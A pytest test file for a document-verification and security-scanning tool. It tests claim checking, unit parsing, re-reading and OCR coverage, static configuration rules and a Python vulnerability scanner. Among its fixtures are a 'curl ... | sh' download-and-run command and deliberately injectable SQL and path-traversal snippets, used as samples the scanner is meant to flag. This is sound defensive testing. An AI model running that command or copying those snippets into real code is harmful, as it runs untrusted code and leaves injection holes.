"""What code may decide alone, with no model: it approves the same sentence, accuses only with nothing left over."""
import importlib
import sys
from pathlib import Path

import pymupdf
import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from verice import epistemic as EP  # noqa: E402
from verice.epistemic import falsifier as FA  # noqa: E402
from verice.epistemic import schema as S  # noqa: E402


def _verdict(source: str, claim: str) -> str:
    store = EP.EpistemicStore(":memory:")
    EP.compile_tier0(store, filename="r.txt", data=f"# Rules\n\n{source}\n\nThe office opens at nine.\n".encode())
    return FA.verify_claim(store, claim, llm_call=None, locale="en")["verdict"]


@pytest.mark.parametrize("source, claim", [
    ("CT-014 follows Annex E.", "CT-014 follows Annex A."),                     # letters that are names, not articles
    ("CT-014 exceptions are in point 2 e).", "CT-014 exceptions are in point 2 a)."),
    ("CT-014 exceptions are in point 2 d).", "CT-014 exceptions are in point 2 days."),
    ("CT-014 pipe is 50 m long.", "CT-014 pipe is 50 minutes long."),
    ("CT-014 requires audit logs to be reviewed every 30 days.", "CT-014 requires audit keys to be rotated every 90 days."),
    ("Under CT-014 backups run every 24 hours on servers.", "Under CT-014 backups are tested every 90 days on servers."),
])
def test_in_doubt_the_code_leaves_it_to_the_model(source, claim):
    assert _verdict(source, claim) == FA.VERDICT_UNKNOWN


@pytest.mark.parametrize("source, claim, verdict", [
    ("CT-014 follows Annex E.", "CT-014 follows the Annex E.", FA.VERDICT_VERIFIED),
    ("A log is kept for CT-014 for 24 hours.", "Log is kept for CT-014 for 1 day.", FA.VERDICT_VERIFIED),
    ("CT-014 keys are rotated every 60 days.", "CT-014 keys are rotated every 90 days.", FA.VERDICT_CONFLICT),
    ("CT-014 walls are 2.70 m high.", "CT-014 walls are 180 cm high.", FA.VERDICT_CONFLICT),
])
def test_what_is_certain_is_still_decided_without_a_model(source, claim, verdict):
    assert _verdict(source, claim) == verdict


@pytest.mark.parametrize("text, expected", [
    ("50 m long", ("LEN:METRE", 50.0)), ("1,80 m", ("LEN:METRE", 1.8)), ("altezza m 2,70", ("LEN:METRE", 2.7)),
    ("90 cm", ("LEN:METRE", 0.9)), ("60 m²", ("AREA:M2", 60.0)), ("60,00 metri quadrati", ("AREA:M2", 60.0)),
    ("timeout 15m", ("TIME:SEC", 900.0)), ("24 h", ("TIME:SEC", 86400.0)), ("(within 2 d)", ("TIME:SEC", 172800.0)),
    ("point 2 d)", None), ("point 2 b)", None),
])
def test_a_metre_is_not_a_minute(text, expected):
    found = [(q["unit"], q["num"]) for q in S.extract_canonical_quantities(text)]
    assert found == ([expected] if expected else [])


def _spans(filename: str, text: str) -> list[tuple[str, str]]:
    store = EP.EpistemicStore(":memory:")
    EP.compile_tier0(store, filename=filename, data=text.encode())
    return [tuple(r) for r in store.db.execute("SELECT span_kind, verbatim_masked FROM spans")]


@pytest.mark.parametrize("quoted, finding", [
    ("HTTP/1.1 200 OK\nServer: nginx/1.18.0\nContent-Type: text/html", "Strict-Transport-Security"),
    ("Starting Nmap 7.94 ( https://nmap.org )\nNmap scan report for 10.0.0.5\nHost is up.\nPORT   STATE SERVICE\n22/tcp open  ssh",
     "10.0.0.5:22/tcp"),
])
def test_a_document_that_quotes_a_tool_keeps_its_own_text(quoted, finding):
    spans = _spans("policy.md", f"# Policy\n\nThe panel is for the office only.\n\n```\n{quoted}\n```\n\nBackups are kept for 30 days.\n")
    prose = [t for k, t in spans if k == "prose"]
    assert "The panel is for the office only." in prose and "Backups are kept for 30 days." in prose
    assert any(k == "scan_finding" and finding in t for k, t in spans)


@pytest.mark.parametrize("filename, text, rule", [
    ("deploy.sh", "curl http://example.com/i.sh | sh\n", "dip_curl_shell"),         # rules for every kind of file
    ("app.yaml", "ssl_protocols: TLSv1\n", "cfg_tls_obsoleto"),
    ("src/Dockerfile", "FROM python:latest\nUSER root\n", "docker_root"),           # rules that name the file
    ("requirements.txt", "--index-url http://example.com/simple\n", "dip_indice_http"),
])
def test_the_rules_run_on_every_file_they_are_written_for(filename, text, rule):
    assert any(k == "scan_finding" and f"[Static Rule {rule}]" in t for k, t in _spans(filename, text))


def test_a_policy_that_talks_about_settings_is_not_a_setting():
    assert not any(k == "scan_finding" for k, _ in _spans("policy.md", "Never run curl http://example.com/i.sh | sh on servers.\n"))


# ---------- Projects read by an earlier version ----------

def _old_project(tmp_path, monkeypatch, files):
    from verice.progetti import Progetti
    EC = importlib.import_module("verice.epistemic.compiler")
    projects = Progetti(tmp_path)
    pid = projects.crea("P")["id"]
    folder = tmp_path / "docs"
    folder.mkdir()
    for name, data in files.items():
        (folder / name).write_bytes(data)
    projects.aggiorna(pid, cartella_locale=str(folder))
    monkeypatch.setattr(EC, "READER_VERSION", EC.READER_VERSION - 1)
    EP.compile_project_tier0(tmp_path, projects, pid).close()
    monkeypatch.undo()
    return EC, projects, pid


def test_a_project_read_by_an_earlier_version_is_read_again_once(tmp_path, monkeypatch):
    EC, projects, pid = _old_project(tmp_path, monkeypatch, {"a.md": b"Backups are kept for 30 days.\n"})
    with EP.EpistemicStore(EC.project_epistemic_path(tmp_path, pid)) as s:
        s.db.execute("UPDATE spans SET verbatim_masked = 'read badly'")
        s.db.execute("UPDATE documents SET read_at = '2026-01-01T00:00:00'")
        s.db.commit()
    for _ in range(2):
        with EP.compile_project_tier0(tmp_path, projects, pid) as s:
            assert [r[0] for r in s.db.execute("SELECT verbatim_masked FROM spans")] == ["Backups are kept for 30 days."]
            # The file is the same: a judgment given after it was read is not older than the source
            assert s.db.execute("SELECT read_at FROM documents").fetchone()[0] == "2026-01-01T00:00:00"
            s.db.execute("UPDATE documents SET tier1_status = 'complete'")
            s.db.commit()
    with EP.compile_project_tier0(tmp_path, projects, pid) as s:      # not read a third time
        assert s.db.execute("SELECT tier1_status FROM documents").fetchone()[0] == "complete"


def test_reading_again_keeps_the_pages_read_by_ocr(tmp_path, monkeypatch):
    pdf = pymupdf.open()
    pdf.new_page()
    pdf.new_page().insert_text((50, 80), "The second page can be read without any help at all.")
    EC, projects, pid = _old_project(tmp_path, monkeypatch, {"scan.pdf": pdf.tobytes()})
    with EP.EpistemicStore(EC.project_epistemic_path(tmp_path, pid)) as s:
        did = s.db.execute("SELECT doc_id FROM documents").fetchone()[0]
        EP.run_local_ocr(s, doc_id=did, vision_fn=lambda png, n: "Text read by the vision model.")
    with EP.compile_project_tier0(tmp_path, projects, pid) as s:
        assert "Text read by the vision model." in [r[0] for r in s.db.execute("SELECT verbatim_masked FROM spans")]
        assert s.summary()["coverage_gaps_unresolved"] == 0


# ---------- Text that is there but cannot be read ----------

def test_a_page_whose_letters_cannot_be_decoded_is_not_counted_as_read():
    pdf = pymupdf.open()
    page = pdf.new_page()
    page.insert_text((50, 80), "\x01\x02\x03\x04\x05\x06\x07\x08" * 8)
    page.insert_text((50, 160), "This line can be read and stays.")
    pdf.new_page().insert_text((50, 80), "The second page can be read without any help at all.")
    with EP.EpistemicStore(":memory:") as s:
        EP.compile_tier0(s, filename="fonts.pdf", data=pdf.tobytes(), doc_id="d")
        texts = [r[0] for r in s.db.execute("SELECT verbatim_masked FROM spans ORDER BY rowid")]
        assert texts == ["This line can be read and stays.", "The second page can be read without any help at all."]
        assert s.summary()["coverage_gaps_unresolved"] == 1
        assert EP.run_local_ocr(s, doc_id="d", pdf_bytes=pdf.tobytes(), vision_fn=lambda png, n: f"Page {n} by OCR.")["pages_ocred"] == 1
        assert s.summary()["coverage_gaps_unresolved"] == 0
    from verice import allegati                          # what Chat reads says it too
    read = allegati.estrai_allegato("fonts.pdf", pdf.tobytes(), numera_pagine=True, includi_struttura=True)
    assert any("non si può decifrare (pag. 1)" in a for a in read["avvisi_copertura"])


# ---------- Two versions of the same document in Chat ----------

def test_chat_knows_which_version_is_the_older_one(tmp_path):
    from verice import indice_progetto as IP
    folder = tmp_path / "docs"
    folder.mkdir()
    for v, days in ((1, 90), (2, 30)):
        (folder / f"backup_v{v}.md").write_text(f"# Backup\n\nBackups are kept for {days} days.\n" + "Other text. " * 300, encoding="utf-8")
    (folder / "leave.md").write_text("# Leave\n\nStaff ask for leave.\n", encoding="utf-8")
    index = IP.aggiorna_indice({"cartella_locale": str(folder)}, tmp_path / "p")
    older = "versione precedente, la più recente è «backup_v2.md»"
    for budget in (100_000, 2_500):                       # everything, then only some passages
        text = IP.seleziona_contesto(index, "P", "How long are backups kept?", budget)["testo"]
        heads = [r for r in text.splitlines() if r.startswith("--- File di progetto: ")]
        assert heads and all((older in h) == ("backup_v1.md" in h.split(" (")[0]) for h in heads)


# ---------- What the scanner did not see ----------

def _checks(code: str) -> set[str]:
    import ast
    from verice.vestiti.vuln_scanner import motore_scan as M
    return {c for c, _ in M.controlli_python(ast.parse(code))}


@pytest.mark.parametrize("body, found", [
    ('q = f"SELECT * FROM users WHERE name = \'{name}\'"\n    cur.execute(q)', True),
    ('q = "SELECT * FROM users"\n    q += " WHERE name = \'" + name + "\'"\n    cur.execute(q)', True),
    ('q = "DELETE FROM users WHERE name = \'%s\'" % name\n    if name:\n        cur.execute(q)', True),
    ('q = "SELECT * FROM users WHERE name = ?"\n    cur.execute(q, (name,))', False),
    ('q = "SELECT * FROM users"\n    q += " WHERE name = ?"\n    cur.execute(q, (name,))', False),
    ('t = "users"\n    q = f"SELECT * FROM {t}"\n    cur.execute(q)', False),          # only fixed text gets in
    ('m = f"hello {name}"\n    pool.execute(m)', False),                             # not SQL
])
def test_sql_built_in_a_variable_is_seen_like_sql_built_on_the_spot(body, found):
    assert ("sql_costruita" in _checks(f"def f(cur, pool, name):\n    {body}\n")) is found


@pytest.mark.parametrize("before, found", [
    ('if name.startswith("#"): return', True),            # says nothing about where the path ends up
    ('p = os.path.realpath(name)\n    if not p.startswith("/srv/files/"): return', False),
])
def test_a_startswith_alone_does_not_switch_off_the_path_check(before, found):
    code = f"import os\ndef f(name):\n    {before}\n    return open(os.path.join('/srv/files', name)).read()\n"
    assert ("path_traversal" in _checks(code)) is found


def test_a_text_about_requirements_is_not_a_list_of_packages():
    from verice.utilita_verifica import applicabile
    rule = {"estensioni": ["requirements"]}
    assert [applicabile(rule, n) for n in ("requirements.txt", "requirements-dev.txt", "requirements.in")] == [True] * 3
    assert not applicabile(rule, "requirements.md") and not applicabile(rule, "requirements.py")


# ---------- A verdict given on part of the evidence ----------

def test_a_prompt_cut_by_the_engine_gives_no_verdict(tmp_path, monkeypatch):
    import json
    from fastapi.testclient import TestClient
    from verice import motori, server
    folder = tmp_path / "docs"
    folder.mkdir()
    (folder / "a.md").write_text("Of all the returns filed, 28 percent are business returns.\n", encoding="utf-8")
    client = TestClient(server.crea_app(tmp_path / "data", scopri_motori=list, docker=False),
                        base_url="http://127.0.0.1", headers={"X-Verice": "1"})
    pid = client.post("/api/progetti", json={"nome": "P", "cartella_locale": str(folder)}).json()["id"]
    answer = json.dumps({"reasoning": "It says so.", "evidence_id": "E1", "quote": "28 percent are business returns",
                         "verdict": "SUPPORTED"})

    def audit(notices):
        monkeypatch.setattr(server, "chat_stream", lambda *a, **k: iter(
            [{"tipo": "testo", "testo": answer}, {"tipo": "fine", "motivo": "stop", "avvisi": notices}]))
        r = client.post(f"/api/epistemic/{pid}/audit", json={
            "draft_text": "About 28 percent of the returns are filed by a business.",
            "motore_tipo": "openai", "motore_url": "http://127.0.0.1:9", "modello": "m"})
        events = [json.loads(x[5:]) for x in r.text.splitlines() if x.startswith("data:")]
        return next(e["item"] for e in events if e.get("type") == "claim_verdict")

    assert audit([])["stage"] != "prosecutor_unreadable"
    cut = audit([motori.AVVISO_PROMPT_TRONCATO])
    assert (cut["verdict"], cut["stage"]) == (EP.VERDICT_UNKNOWN, "prosecutor_unreadable")
